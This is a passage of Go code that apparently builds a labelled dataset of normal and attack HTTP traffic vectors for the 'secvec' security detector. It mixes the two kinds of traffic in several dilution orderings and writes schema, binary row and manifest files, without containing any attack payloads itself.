			headNormals := nNormal * 4 / 5
			if headNormals < 1 && nNormal > 1 {
				headNormals = nNormal - 1
			}
			for k := 0; k < headNormals; k++ {
				emitNormal(k)
			}
			for k := 0; k < nAttacks; k++ {
				emitAttack(k)
			}
			for k := headNormals; k < nNormal; k++ {
				emitNormal(k)
			}
		case 1: // attack probes precede the normal traffic (post-dilution)
			for k := 0; k < nAttacks; k++ {
				emitAttack(k)
			}
			for k := 0; k < nNormal; k++ {
				emitNormal(k)
			}
		case 2: // interleaved dilution
			attackEvery := nNormal / (nAttacks + 1)
			if attackEvery < 1 {
				attackEvery = 1
			}
			nextAttack := 1
			for k := 0; k < nNormal; k++ {
				emitNormal(k)
				if nextAttack <= nAttacks && ((k+1)%attackEvery == 0 || k == nNormal-1) {
					emitAttack(nextAttack - 1)
					nextAttack++
				}
			}
			for nextAttack <= nAttacks {
				emitAttack(nextAttack - 1)
				nextAttack++
			}
		default: // intra-packet benign prose camouflage around URL query probe
			for k := 0; k < nAttacks; k++ {
				emitAttack(k)
			}
			for k := 0; k < nNormal; k++ {
				emitNormal(k)
			}
		}
		r.finish()
	}
}

// ==================== Output ====================

type familyDoc struct {
	Index      int    `json:"index"`
	Name       string `json:"name"`
	SignalFlag uint16 `json:"signal_flag"`
}

type schemaDoc struct {
	Width       int                                            `json:"width"`
	ActiveWidth int                                            `json:"active_width"`
	Dims        [secvec.DimStateModelVec]secvec.ClusterDimSpec `json:"dims"`
	Families    []familyDoc                                    `json:"families"`
}

type manifestDoc struct {
	TotalRows           int                       `json:"total_rows"`
	RowBytes            int                       `json:"row_bytes"`
	Width               int                       `json:"width"`
	ActiveWidth         int                       `json:"active_width"`
	ByQuadrant          map[string]int            `json:"by_quadrant"`
	BySplit             map[string]int            `json:"by_split"`
	ByFamily            map[string]int            `json:"by_family"`
	BySplitFamily       map[string]map[string]int `json:"by_split_family"`
	ScenariosByQuadrant map[string]int            `json:"scenarios_by_quadrant"`
}

func writeJSON(path string, v any) error {
	b, err := json.MarshalIndent(v, "", "  ")
	if err != nil {
		return err
	}
	b = append(b, '\n')
	return os.WriteFile(path, b, 0o644)
}

func main() {
	datasetsDir := flag.String("datasets", "./examples/datasets", "dataset directory")
	outDir := flag.String("out", "/tmp/secvec-cluster-data", "output directory")
	flag.Parse()

	c, err := loadCorpus(*datasetsDir)
	if err != nil {
		fmt.Fprintln(os.Stderr, "load datasets:", err)
		os.Exit(1)
	}
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		fmt.Fprintln(os.Stderr, "default HTTP detector:", err)
		os.Exit(1)
	}
	cfg, err := secvec.DefaultHTTPScreenConfig()
	if err != nil {
		fmt.Fprintln(os.Stderr, "default HTTP screen config:", err)
		os.Exit(1)
	}
	w := new(secvec.HTTPRegionWorkspace)
	defer w.Close()
	pmodel, err := secvec.DefaultPayloadModel()
	if err != nil {
		fmt.Fprintln(os.Stderr, "default payload model:", err)
		os.Exit(1)
	}
	clusterCfg := secvec.DefaultStateClusterConfig()
	clusterCfg.ActorSlots = 128
	clusterCfg.IPCompanionSlots = 128
	clusterCfg.RouteParentSlots = 64
	clusterCfg.RouteChildSlots = 128
	clusterCfg.CampaignSlots = 128
	clusterCfg.DisableDecay = true
	clusterCfg.HalfLife = 24 * time.Hour
	clusterCfg.IdleExpire = 48 * time.Hour
	clusterCfg.DisableDefaultModel = true

	g := &generator{
		c:                 c,
		d:                 d,
		cfg:               cfg,
		w:                 w,
		pmodel:            pmodel,
		sc:                secvec.NewStateClusterer(clusterCfg),
		seen:              make(map[[secvec.DimStateModelActive]float32]uint8),
		quadrantRows:      make(map[string]int),
		splitRows:         make(map[int]int),
		familyRows:        make(map[int]int),
		splitFamilyRows:   make(map[int]map[int]int),
		quadrantScenarios: make(map[string]int),
	}
	g.cmsWork = make(map[string][]string)

	g.normalPool = g.preselectNormalPayloads()
	cmsPools := g.preselectCMSPayloads()
	g.buildN1()
	g.buildN2(cmsPools)
	g.buildP1BlindProbe()
	g.buildP1SequentialIDOR()
	g.buildP1CredentialStuffing()
	g.buildP1ReconScan()
	g.buildP1DistributedCampaign()
	g.buildP1AutomatedCadence()
	g.buildP1RareOutlierDiluted()
	g.buildP2Diluted()

	if err := os.MkdirAll(*outDir, 0o755); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	specs := secvec.AllStateModelDimSpecs()
	families := make([]familyDoc, 0, secvec.NumStateThreatFamilies)
	for i := 1; i <= secvec.NumStateThreatFamilies; i++ {
		f := secvec.StateThreatFamily(i)
		families = append(families, familyDoc{Index: i, Name: f.String(), SignalFlag: uint16(f.SignalFlag())})
	}
	schema := schemaDoc{Width: secvec.DimStateModelVec, ActiveWidth: secvec.DimStateModelActive, Dims: specs, Families: families}
	if err := writeJSON(filepath.Join(*outDir, "schema.json"), schema); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	if err := os.WriteFile(filepath.Join(*outDir, "clusters.bin"), g.rows.Bytes(), 0o644); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	manifest := manifestDoc{
		TotalRows:           g.totalRows,
		RowBytes:            stateRowBytes,
		Width:               secvec.DimStateModelVec,
		ActiveWidth:         secvec.DimStateModelActive,
		ByQuadrant:          g.quadrantRows,
		BySplit:             make(map[string]int),
		ByFamily:            make(map[string]int),
		BySplitFamily:       make(map[string]map[string]int),
		ScenariosByQuadrant: g.quadrantScenarios,
	}
	for i := 0; i < 3; i++ {
		manifest.BySplit[strconv.Itoa(i)] = g.splitRows[i]
	}
	for f := 0; f <= secvec.NumStateThreatFamilies; f++ {
		manifest.ByFamily[strconv.Itoa(f)] = g.familyRows[f]
	}
	for s := 0; s < 3; s++ {
		manifest.BySplitFamily[strconv.Itoa(s)] = make(map[string]int)
		for f := 0; f <= secvec.NumStateThreatFamilies; f++ {
			manifest.BySplitFamily[strconv.Itoa(s)][strconv.Itoa(f)] = g.splitFamilyRows[s][f]
		}
	}
	if err := writeJSON(filepath.Join(*outDir, "manifest.json"), manifest); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	fmt.Printf("wrote %d rows (%d bytes) to %s: by_quadrant=%v by_split=%v by_family=%v\n",
		g.totalRows, g.totalRows*stateRowBytes, *outDir, g.quadrantRows, manifest.BySplit, manifest.ByFamily)
}
